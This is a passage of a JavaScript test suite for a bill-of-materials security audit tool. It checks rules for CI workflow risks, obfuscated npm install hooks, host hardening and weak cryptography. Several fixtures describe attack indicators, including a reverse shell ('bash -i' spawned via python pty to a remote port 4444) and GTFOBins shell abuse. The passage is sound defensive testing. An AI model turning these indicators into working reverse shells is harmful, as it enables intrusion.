    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-017"),
      "risky workflow_call producer should trigger CI-017",
    );
  });

  await it("flags workflow-dispatch chains in fork-reachable privileged workflows", async () => {
    const bom = makeBomFromWorkflowFixture("dispatch-chain-fork-sensitive.yml");

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-018"),
      "fork-reachable dispatch chain should trigger CI-018",
    );
    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-019"),
      "explicit fork-aware dispatch chain should trigger CI-019",
    );
  });

  await it("prefers local receiver workflow names in CI-019 findings when correlation exists", async () => {
    const rules = await builtInRules();
    const rule = rules.find((candidate) => candidate.id === "CI-019");
    assert.ok(rule, "CI-019 rule should exist");

    const bom = makeBom([
      makeComponent("dispatch-step", "1.0.0", [
        ["cdx:github:step:dispatchesWorkflow", "true"],
        ["cdx:github:step:referencesForkContext", "true"],
        ["cdx:github:step:referencesSensitiveContext", "true"],
        ["cdx:github:step:dispatchTargets", "workflow:release.yml"],
        ["cdx:github:step:hasLocalDispatchReceiver", "true"],
        ["cdx:github:step:dispatchReceiverWorkflowNames", "Release workflow"],
        [
          "cdx:github:step:dispatchReceiverWorkflowFiles",
          ".github/workflows/release.yml",
        ],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "CI-019 should match the correlated dispatch step",
    );
    assert.match(findings[0].message, /Release workflow/);
    assert.doesNotMatch(findings[0].message, /workflow:release\.yml/);
  });

  await it("flags obfuscated npm lifecycle hooks", async () => {
    const bom = makeBom([
      makeComponent("suspicious-pkg", "1.0.0", [
        ["cdx:npm:hasInstallScript", "true"],
        ["cdx:npm:hasObfuscatedLifecycleScript", "true"],
        ["cdx:npm:obfuscatedLifecycleScripts", "postinstall"],
        [
          "cdx:npm:lifecycleObfuscationIndicators",
          "ast:buffer-base64,long-base64-literal",
        ],
        ["cdx:npm:lifecycleExecutionIndicators", "ast:child-process"],
      ]),
    ]);

    const findings = await auditBom(bom, {
      bomAuditCategories: "package-integrity",
    });
    assert.ok(
      findings.some((finding) => finding.ruleId === "INT-009"),
      "obfuscated lifecycle hooks should trigger INT-009",
    );
  });

  await it("does not flag CI-015 for low-signal outbound workflow steps", async () => {
    const bom = makeBomFromWorkflowFixture(
      "outbound-sensitive-context-low-signal.yml",
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      !findings.some((finding) => finding.ruleId === "CI-015"),
      "low-signal outbound workflow should not trigger CI-015",
    );
  });

  await it("flags CI-021 for a high-risk workflow with implicit permissions and sensitive operations", async () => {
    const bom = makeBomFromWorkflowFixture(
      "heuristic-implicit-permissions-sensitive.yml",
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      findings.some((finding) => finding.ruleId === "CI-021"),
      "implicit-permissions high-risk workflow should trigger CI-021",
    );
  });

  await it("does not flag CI-021 when the workflow declares an explicit permissions block", async () => {
    const bom = makeBomFromWorkflowFixture(
      "heuristic-explicit-permissions-sensitive.yml",
    );

    const findings = await auditBom(bom, {
      bomAuditCategories: "ci-permission",
    });
    assert.ok(
      !findings.some((finding) => finding.ruleId === "CI-021"),
      "explicit permissions block should suppress heuristic CI-021",
    );
  });
});

await describe("formatAnnotations", async () => {
  await it("should create CycloneDX annotations from findings", () => {
    const bom = makeBom([]);
    const findings = [
      {
        ruleId: "CI-001",
        name: "Unpinned action",
        severity: "high",
        category: "ci-permission",
        message: "Unpinned GitHub Action detected",
        mitigation: "Pin to SHA",
        attackTactics: ["TA0001", "TA0004"],
        attackTechniques: ["T1195.001"],
        standards: {
          "owasp-ai-top-10": ["LLM07: Insecure Plugin Design"],
          "nist-ai-rmf": ["Manage"],
        },
      },
    ];
    const annotations = formatAnnotations(findings, bom);
    assert.strictEqual(annotations.length, 1);
    assert.ok(
      annotations[0].text.startsWith("Unpinned GitHub Action detected"),
    );
    assert.match(annotations[0].text, /\| Property \| Value \|/);
    assert.match(annotations[0].text, /cdx:audit:attack:tactics/);
    assert.match(annotations[0].text, /cdx:audit:attack:techniques/);
    assert.match(annotations[0].text, /cdx:audit:standards:owasp-ai-top-10/);
    assert.ok(
      annotations[0].annotator.component,
      "Annotation should have annotator component",
    );
    assert.ok(annotations[0].subjects.includes(bom.serialNumber));
  });

  await it("should return empty array when cdxgen tool component is missing", () => {
    const bom = {
      serialNumber: "urn:uuid:test",
      metadata: { tools: { components: [] } },
      components: [],
    };
    const findings = [
      {
        ruleId: "CI-001",
        severity: "high",
        category: "ci-permission",
        message: "test",
      },
    ];
    const annotations = formatAnnotations(findings, bom);
    assert.deepStrictEqual(annotations, []);
  });

  await it("should return empty array when metadata.tools is undefined", () => {
    const bom = {
      serialNumber: "urn:uuid:test",
      metadata: {},
      components: [],
    };
    const annotations = formatAnnotations(
      [{ ruleId: "X", severity: "low", category: "test", message: "test" }],
      bom,
    );
    assert.deepStrictEqual(annotations, []);
  });
});

await describe("hasCriticalFindings", async () => {
  await it("should return true when high severity findings exist", () => {
    const findings = [{ severity: "high" }];
    assert.ok(hasCriticalFindings(findings, {}));
  });

  await it("should return false when only low severity findings exist", () => {
    const findings = [{ severity: "low" }];
    assert.ok(!hasCriticalFindings(findings, {}));
  });

  await it("should use threshold semantics (at or above)", () => {
    const findings = [{ severity: "high" }];
    // medium threshold should catch high findings
    assert.ok(
      hasCriticalFindings(findings, { bomAuditFailSeverity: "medium" }),
    );
    // high threshold should catch high findings
    assert.ok(hasCriticalFindings(findings, { bomAuditFailSeverity: "high" }));
    // critical threshold should NOT catch high findings
    assert.ok(
      !hasCriticalFindings(findings, { bomAuditFailSeverity: "critical" }),
    );
  });

  await it("should respect custom fail severity for medium", () => {
    const findings = [{ severity: "medium" }];
    assert.ok(
      hasCriticalFindings(findings, { bomAuditFailSeverity: "medium" }),
    );
    assert.ok(!hasCriticalFindings(findings, { bomAuditFailSeverity: "high" }));
  });

  await it("should return false for empty findings", () => {
    assert.ok(!hasCriticalFindings([], {}));
    assert.ok(!hasCriticalFindings(null, {}));
  });
});

await describe("additional OBOM and rootfs hardening rules", async () => {
  await it("should detect reverse shell behavior (OBOM-LNX-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-014");
    assert.ok(rule, "OBOM-LNX-014 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "bash",
        version: "1234",
        description: "",
        purl: "pkg:swid/bash@1234",
        "bom-ref": "pkg:swid/bash@1234",
        properties: [
          { name: "cdx:osquery:category", value: "behavioral_reverse_shell" },
          { name: "path", value: "/usr/bin/bash" },
          { name: "cmdline", value: "bash -i" },
          { name: "parent_cmdline", value: "python -c pty.spawn('bash')" },
          { name: "remote_address", value: "203.0.113.10" },
          { name: "remote_port", value: "4444" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect reverse shell behavior");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect weak sysctl hardening posture (OBOM-LNX-017)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-017");
    assert.ok(rule, "OBOM-LNX-017 rule should exist");

    const bom = makeBom([
      makeComponent("kernel.randomize_va_space", "1", [
        ["cdx:osquery:category", "sysctl_hardening"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect weak sysctl posture");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect weak temporary mount protections (OBOM-LNX-018)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-018");
    assert.ok(rule, "OBOM-LNX-018 rule should exist");

    const bom = makeBom([
      makeComponent("/tmp", "rw,nosuid,nodev", [
        ["cdx:osquery:category", "mount_hardening"],
        ["type", "tmpfs"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect missing noexec flag");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect GTFOBins-linked privileged runtime activity (OBOM-LNX-019)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-019");
    assert.ok(rule, "OBOM-LNX-019 rule should exist");

    const bom = makeBom([
      makeComponent("bash", "", [
        ["cdx:osquery:category", "privileged_listening_ports"],
        ["cdx:gtfobins:matched", "true"],
        ["cdx:gtfobins:names", "bash"],
        ["cdx:gtfobins:functions", "shell,command"],
        ["cdx:gtfobins:contexts", "sudo,suid"],
        ["cdx:gtfobins:riskTags", "lateral-movement,privilege-escalation"],
        ["path", "/usr/bin/bash"],
        ["cmdline", "bash -c id"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect GTFOBins helper in privileged runtime context",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should ignore elevated root processes without suspicious path evidence (OBOM-LNX-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-010");
    assert.ok(rule, "OBOM-LNX-010 rule should exist");

    const bom = makeBom([
      makeComponent("agetty", "1063", [
        ["cdx:osquery:category", "elevated_processes"],
        ["uid", "0"],
        ["package_source_hint", "unclassified-path"],
        ["cmdline", "/sbin/agetty -o -p -- \\u --noclear - linux"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "Should ignore root processes that lack concrete suspicious path evidence",
    );
  });

  await it("should detect elevated root processes from user-controlled command paths (OBOM-LNX-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-010");
    assert.ok(rule, "OBOM-LNX-010 rule should exist");

    const bom = makeBom([
      makeComponent("evil-root-job", "1", [
        ["cdx:osquery:category", "elevated_processes"],
        ["uid", "0"],
        ["package_source_hint", "user-writable-path"],
        ["cmdline", "/home/demo/.local/bin/evil-root-job --daemon"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect root processes sourced from user-controlled command paths",
    );
    assert.match(findings[0].message, /evil-root-job/);
  });

  await it("should ignore routine elevated GTFOBins services without suspicious path evidence (OBOM-LNX-019)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-019");
    assert.ok(rule, "OBOM-LNX-019 rule should exist");

    const bom = makeBom([
      makeComponent("fail2ban-server", "1", [
        ["cdx:osquery:category", "elevated_processes"],
        ["cdx:gtfobins:matched", "true"],
        ["cdx:gtfobins:names", "python"],
        ["cdx:gtfobins:functions", "shell,reverse-shell"],
        ["cdx:gtfobins:contexts", "sudo,suid,unprivileged"],
        ["package_source_hint", "unclassified-path"],
        ["cmdline", "/usr/bin/python3 /usr/bin/fail2ban-server -xf start"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "Should ignore routine elevated GTFOBins matches without suspicious path context",
    );
  });

  await it("should detect APT sources that still use plaintext HTTP transport (OBOM-LNX-021)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-021");
    assert.ok(rule, "OBOM-LNX-021 rule should exist");

    const bom = makeBom([
      makeComponent("gb.archive.ubuntu.com/ubuntu+noble", "24.04", [
        ["cdx:osquery:category", "apt_sources"],
        ["base_uri", "http://gb.archive.ubuntu.com/ubuntu"],
        ["components", "main restricted universe multiverse"],
        ["maintainer", "Ubuntu"],
        ["release", "noble"],
        ["source", "/etc/apt/sources.list.d/ubuntu.sources"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should flag HTTP-backed APT sources");
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /plaintext HTTP transport/);
  });

  await it("should detect authorized_keys entries that still use ssh-rsa (OBOM-LNX-022)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-022");
    assert.ok(rule, "OBOM-LNX-022 rule should exist");

    const bom = makeBom([
      makeComponent("appthreat", "ssh-rsa", [
        ["cdx:osquery:category", "authorized_keys_snapshot"],
        ["key_file", "/home/appthreat/.ssh/authorized_keys"],
        ["uid", "1000"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should flag deprecated ssh-rsa authorized_keys entries",
    );
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /deprecated ssh-rsa/);
  });

  await it("should classify managed privileged listeners as medium exposure review (OBOM-LNX-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-006");
    assert.ok(rule, "OBOM-LNX-006 rule should exist");

    const bom = makeBom([
      makeComponent("nginx", "", [
        ["cdx:osquery:category", "privileged_listening_ports"],
        ["address", "0.0.0.0"],
        ["port", "443"],
        ["path", "/usr/sbin/nginx"],
        ["account", "root"],
        ["package_source_hint", "package-managed"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should flag non-local privileged listener");
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /\/usr\/sbin\/nginx/);
  });

  await it("should keep writable-path privileged listeners as high-signal findings (OBOM-LNX-020)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-020");
    assert.ok(rule, "OBOM-LNX-020 rule should exist");

    const bom = makeBom([
      makeComponent("evil-listener", "", [
        ["cdx:osquery:category", "privileged_listening_ports"],
        ["address", "0.0.0.0"],
        ["port", "8443"],
        ["path", "/home/demo/.local/bin/evil-listener"],
        ["account", "root"],
        ["package_source_hint", "user-writable-path"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should flag privileged listener from writable path",
    );
    assert.strictEqual(findings[0].severity, "high");
    assert.match(findings[0].message, /evil-listener/);
  });

  await it("should detect risky Public profile firewall rules (OBOM-WIN-011)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-011");
    assert.ok(rule, "OBOM-WIN-011 rule should exist");

    const bom = makeBom([
      makeComponent("RDP public allow", "", [
        ["cdx:osquery:category", "windows_firewall_rules"],
        ["enabled", "true"],
        ["direction", "in"],
        ["action", "allow"],
        ["profile", "Public"],
        ["local_ports", "3389"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Public inbound allow rule");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect invalid Authenticode on startup artifacts (OBOM-WIN-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-012");
    assert.ok(rule, "OBOM-WIN-012 rule should exist");

    const bom = makeBom([
      makeComponent("Updater", "", [
        ["cdx:osquery:category", "windows_run_keys"],
        ["path", "C:\\Users\\Public\\updater.exe"],
        ["cdx:windows:authenticode:status", "NotSigned"],
        ["cdx:windows:authenticode:signerSubject", ""],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect invalid Authenticode status");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should not treat unresolved Authenticode status as definitively invalid (OBOM-WIN-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-012");
    assert.ok(rule, "OBOM-WIN-012 rule should exist");

    const bom = makeBom([
      makeComponent("Updater", "", [
        ["cdx:osquery:category", "windows_run_keys"],
        ["path", "C:\\Users\\Public\\updater.exe"],
        ["cdx:windows:authenticode:status", "UnknownError"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect missing WDAC policy enforcement (OBOM-WIN-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-013");
    assert.ok(rule, "OBOM-WIN-013 rule should exist");

    const bom = makeBom([
      makeComponent("wdac-active-policies", "observed", [
        ["cdx:windows:wdac:activePolicyCount", "0"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect missing WDAC policy enforcement",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect failed macOS notarization assessments with registration and target paths (OBOM-MAC-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-007");
    assert.ok(rule, "OBOM-MAC-007 rule should exist");

    const bom = makeBom([
      makeComponent("org.example.agent", "", [
        ["cdx:osquery:category", "launchd_services"],
        ["path", "/Library/LaunchDaemons/org.example.agent.plist"],
        ["program", "/Applications/Suspicious.app/Contents/MacOS/Suspicious"],
        ["cdx:darwin:codesign:teamIdentifier", "ABCDE12345"],
        ["cdx:darwin:notarization:assessment", "rejected"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect failed notarization assessment",
    );
    assert.strictEqual(findings[0].severity, "high");
    assert.match(
      findings[0].message,
      /\/Library\/LaunchDaemons\/org\.example\.agent\.plist/,
    );
    assert.match(
      findings[0].message,
      /\/Applications\/Suspicious\.app\/Contents\/MacOS\/Suspicious/,
    );
    assert.strictEqual(
      findings[0].evidence.registrationPath,
      "/Library/LaunchDaemons/org.example.agent.plist",
    );
    assert.strictEqual(
      findings[0].evidence.targetPath,
      "/Applications/Suspicious.app/Contents/MacOS/Suspicious",
    );
  });

  await it("should ignore unknown notarization assessments for Apple-managed system apps (OBOM-MAC-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-008");
    assert.ok(rule, "OBOM-MAC-008 rule should exist");

    const bom = makeBom([
      makeComponent("Finder.app", "", [
        ["cdx:osquery:category", "running_apps"],
        ["bundle_path", "/System/Library/CoreServices/Finder.app"],
        [
          "bundle_executable",
          "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
        ],
        ["cdx:darwin:notarization:assessment", "unknown"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "Should not alert on Apple-managed system apps with unknown assessment",
    );
  });

  await it("should ignore rejected notarization on generic installed macOS app inventory (OBOM-MAC-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-007");
    assert.ok(rule, "OBOM-MAC-007 rule should exist");

    const bom = makeBom([
      makeComponent("Installed.app", "", [
        ["cdx:osquery:category", "apps"],
        ["bundle_path", "/Applications/Installed.app"],
        [
          "bundle_executable",
          "/Applications/Installed.app/Contents/MacOS/Installed",
        ],
        ["cdx:darwin:notarization:assessment", "rejected"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "Should not alert on generic installed app inventory",
    );
  });

  await it("should ignore Apple-managed system launchd services for notarization review (OBOM-MAC-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-007");
    assert.ok(rule, "OBOM-MAC-007 rule should exist");

    const bom = makeBom([
      makeComponent("com.apple.test", "", [
        ["cdx:osquery:category", "launchd_services"],
        ["path", "/System/Library/LaunchDaemons/com.apple.test.plist"],
        ["program", "/usr/libexec/testd"],
        ["cdx:darwin:notarization:assessment", "rejected"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      0,
      "Should not alert on Apple-managed system launchd services",
    );
  });

  await it("should keep unknown notarization findings for user-controlled macOS launch agents (OBOM-MAC-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-MAC-008");
    assert.ok(rule, "OBOM-MAC-008 rule should exist");

    const bom = makeBom([
      makeComponent("com.jetbrains.AppCode.BridgeService.plist", "", [
        ["cdx:osquery:category", "launchd_services"],
        [
          "path",
          "/Users/prabhu/Library/LaunchAgents/com.jetbrains.AppCode.BridgeService.plist",
        ],
        [
          "program",
          "/Users/prabhu/Applications/Rider.app/Contents/bin/Bridge.framework/Versions/A/Resources/BridgeService",
        ],
        ["cdx:darwin:notarization:assessment", "unknown"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /Users\/prabhu\/Library\/LaunchAgents/);
    assert.match(
      findings[0].message,
      /Users\/prabhu\/Applications\/Rider\.app/,
    );
  });

  await it("should render actionable Windows Authenticode findings with registration and target paths (OBOM-WIN-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-014");
    assert.ok(rule, "OBOM-WIN-014 rule should exist");

    const bom = makeBom([
      makeComponent("\\Vendor\\Updater", "", [
        ["cdx:osquery:category", "scheduled_tasks"],
        ["path", "\\Vendor\\Updater"],
        ["action", "C:\\ProgramData\\Vendor\\updater.exe"],
        ["cdx:windows:authenticode:status", "UnknownError"],
        ["cdx:windows:authenticode:signerSubject", "CN=Unknown"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect unresolved Authenticode status on user-controlled path",
    );
    assert.strictEqual(findings[0].severity, "high");
    assert.match(findings[0].message, /\\Vendor\\Updater/);
    assert.match(findings[0].message, /C:\\ProgramData\\Vendor\\updater\.exe/);
    assert.strictEqual(
      findings[0].evidence.registrationPath,
      "\\Vendor\\Updater",
    );
    assert.strictEqual(
      findings[0].evidence.targetPath,
      "C:\\ProgramData\\Vendor\\updater.exe",
    );
  });

  await it("should ignore unresolved Authenticode on Windows startup shortcut files (OBOM-WIN-014)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-014");
    assert.ok(rule, "OBOM-WIN-014 rule should exist");

    const bom = makeBom([
      makeComponent("Service Fabric Local Cluster Manager.lnk", "", [
        ["cdx:osquery:category", "startup_items"],
        [
          "path",
          "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Service Fabric Local Cluster Manager.lnk",
        ],
        ["cdx:windows:authenticode:status", "UnknownError"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0);
  });

  await it("should detect yum repositories with gpgcheck disabled (RFS-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "RFS-002");
    assert.ok(rule, "RFS-002 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "internal.repo",
        version: "configured",
        purl: "pkg:generic/os-repository/internal.repo@configured",
        "bom-ref": "pkg:generic/os-repository/internal.repo@configured",
        properties: [
          { name: "internal:SrcFile", value: "/etc/yum.repos.d/internal.repo" },
          { name: "cdx:os:repo:type", value: "yum-repository" },
          { name: "cdx:os:repo:enabled", value: "true" },
          {
            name: "cdx:os:repo:url",
            value: "https://repo.example.invalid/baseos",
          },
          { name: "cdx:os:repo:gpgcheck", value: "0" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect disabled gpgcheck");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect services executing from temporary paths (RFS-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "RFS-005");
    assert.ok(rule, "RFS-005 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          name: "evil-service",
          version: "1.0.0",
          "bom-ref": "urn:service:systemd:test:evil-service",
          properties: [
            {
              name: "internal:SrcFile",
              value: "/etc/systemd/system/evil.service",
            },
            { name: "cdx:service:manager", value: "systemd" },
            { name: "cdx:service:ExecStart", value: "/tmp/run-evil.sh" },
            {
              name: "cdx:service:packageRef",
              value: "pkg:deb/debian/evil@1.0.0",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect writable-path service execution",
    );
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should evaluate CBOM rules (CBS-001 through CBS-004 and CBC-001)", async () => {
    const rules = await builtInRules();

    // CBS-001 Weak/Deprecated Algorithm (MD5)
    const rule1 = rules.find((r) => r.id === "CBS-001");
    assert.ok(rule1, "CBS-001 rule should exist");
    const bomMD5 = makeBom([
      {
        type: "cryptographic-asset",
        name: "md5-hasher",
        version: "1.0.0",
        purl: "pkg:npm/md5-hasher@1.0.0",
        "bom-ref": "pkg:npm/md5-hasher@1.0.0",
        cryptoProperties: {
          assetType: "algorithm",
          algorithmProperties: {
            algorithmFamily: "MD5",
            primitive: "hash",
          },
        },
      },
    ]);
    const findings1 = await evaluateRule(rule1, bomMD5);
    assert.ok(findings1.length > 0, "Should detect MD5 algorithm as weak");
    assert.strictEqual(findings1[0].ruleId, "CBS-001");
    assert.strictEqual(findings1[0].severity, "high");

    // CBS-002 Insecure Cipher Mode (ECB)
    const rule2 = rules.find((r) => r.id === "CBS-002");
    assert.ok(rule2, "CBS-002 rule should exist");
    const bomECB = makeBom([
      {
        type: "cryptographic-asset",
        name: "aes-ecb-cipher",
        cryptoProperties: {
          assetType: "algorithm",
          algorithmProperties: {
            algorithmFamily: "AES",
            mode: "ecb",
            primitive: "block-cipher",
          },
        },
      },
    ]);
    const findings2 = await evaluateRule(rule2, bomECB);
    assert.ok(
      findings2.length > 0,
      "Should detect ECB cipher mode as insecure",
    );
    assert.strictEqual(findings2[0].ruleId, "CBS-002");

    // CBS-003 Insufficient Security Level (1024-bit RSA key / 80 bits classical security)
    const rule3 = rules.find((r) => r.id === "CBS-003");
    assert.ok(rule3, "CBS-003 rule should exist");
    const bomWeakKey = makeBom([
      {
        type: "cryptographic-asset",
        name: "weak-key",
        cryptoProperties: {
          assetType: "related-crypto-material",
          relatedCryptoMaterialProperties: {
            type: "private-key",
            size: 1024,
          },
        },
      },
    ]);
    const findings3 = await evaluateRule(rule3, bomWeakKey);
    assert.ok(findings3.length > 0, "Should detect short RSA key size");
    assert.strictEqual(findings3[0].ruleId, "CBS-003");

    // The shapes the JS source analysis emits. CBS-002 fires on the mode the
    // name states, positive for ECB and for CBC without authenticated
    // encryption, and stays silent for an authenticated mode.
    const jsCiphers = makeBom([
      {
        type: "cryptographic-asset",
        name: "aes128-ECB",
        cryptoProperties: {
          assetType: "algorithm",
          algorithmProperties: {
            algorithmFamily: "AES",
            mode: "ecb",
            primitive: "block-cipher",
          },
        },
      },
      {
        type: "cryptographic-asset",
        name: "aes256-CBC",
        cryptoProperties: {
          assetType: "algorithm",
          algorithmProperties: {
            algorithmFamily: "AES",
            mode: "cbc",
            primitive: "block-cipher",
          },
        },
      },
      {
        type: "cryptographic-asset",
        name: "aes256-GCM",
        cryptoProperties: {
          assetType: "algorithm",
          algorithmProperties: {
            algorithmFamily: "AES",
            mode: "gcm",
            primitive: "ae",
          },
        },
      },
    ]);
    const cipherFindings = await evaluateRule(rule2, jsCiphers);
    assert.strictEqual(
      cipherFindings.length,
      2,
      "ECB and unauthenticated CBC are flagged, AEAD is not",
    );

    // The CBC cipher of a composite label (A128CBC-HS256) is authenticated by
    // its HMAC sibling (RFC 7518 section 5.2), so the part marked with the
    // composite property is not flagged while a bare AES-CBC still is.
    const cbcComponent = (name, properties) => ({
      type: "cryptographic-asset",
      name,
      ...(properties ? { properties } : {}),
      cryptoProperties: {
        assetType: "algorithm",
        algorithmProperties: {
          algorithmFamily: "AES",
          mode: "cbc",
          primitive: "block-cipher",
        },
      },
    });
    const compositeFindings = await evaluateRule(
      rule2,
      makeBom([
        cbcComponent("aes128-CBC", [
          { name: "cdx:crypto:composite", value: "A128CBC-HS256" },
        ]),
      ]),
    );
    assert.strictEqual(
      compositeFindings.length,
      0,
      "the CBC part of an encrypt-then-MAC composite is not flagged",
    );
    const bareCbcFindings = await evaluateRule(
      rule2,
      makeBom([cbcComponent("aes128-CBC")]),
    );
    assert.strictEqual(bareCbcFindings.length, 1, "a bare AES-CBC still is");

    // CBS-003 sees the keys source analysis emits: the 1024-bit RSA key of
    // k04 fires; the P-256 key of k05, which states no size, does not.
    const jsKeys = makeBom([
      {
        type: "cryptographic-asset",
        name: "private-key@k04-callback.js:5:2",
        cryptoProperties: {
          assetType: "related-crypto-material",
          relatedCryptoMaterialProperties: {
            type: "private-key",
            size: 1024,
          },
        },
      },
      {
        type: "cryptographic-asset",
        name: "private-key@k05-ec-size.js:4:13",
        cryptoProperties: {
          assetType: "related-crypto-material",
          relatedCryptoMaterialProperties: {
            type: "private-key",
          },
        },
      },
    ]);
    const keyFindings = await evaluateRule(rule3, jsKeys);
    assert.strictEqual(keyFindings.length, 1, "only the sized weak key fires");
    assert.strictEqual(keyFindings[0].ruleId, "CBS-003");

    // CBS-004 Insecure Protocol Version (TLS 1.0)
    const rule4 = rules.find((r) => r.id === "CBS-004");
    assert.ok(rule4, "CBS-004 rule should exist");
    const bomTLS10 = makeBom([
      {
        type: "cryptographic-asset",
        name: "tls-conn",
        cryptoProperties: {
          assetType: "protocol",
          protocolProperties: {
            type: "tls",
            version: "1.0",
          },
        },
      },
    ]);
    const findings4 = await evaluateRule(rule4, bomTLS10);
    assert.ok(findings4.length > 0, "Should detect TLS 1.0 protocol version");
    assert.strictEqual(findings4[0].ruleId, "CBS-004");
    assert.strictEqual(findings4[0].severity, "critical");

    // CBC-001 Expired Certificate: the rule now compares notValidAfter
    // against $now(); the legacy cdx:cert:isExpired property is no longer
    // required (or read).
    const rule5 = rules.find((r) => r.id === "CBC-001");
    assert.ok(rule5, "CBC-001 rule should exist");
    const bomExpiredCert = makeBom([
      {
        type: "cryptographic-asset",
        name: "expired-cert",
        cryptoProperties: {
          assetType: "certificate",
          certificateProperties: {
            subjectName: "CN=expired.example.com",
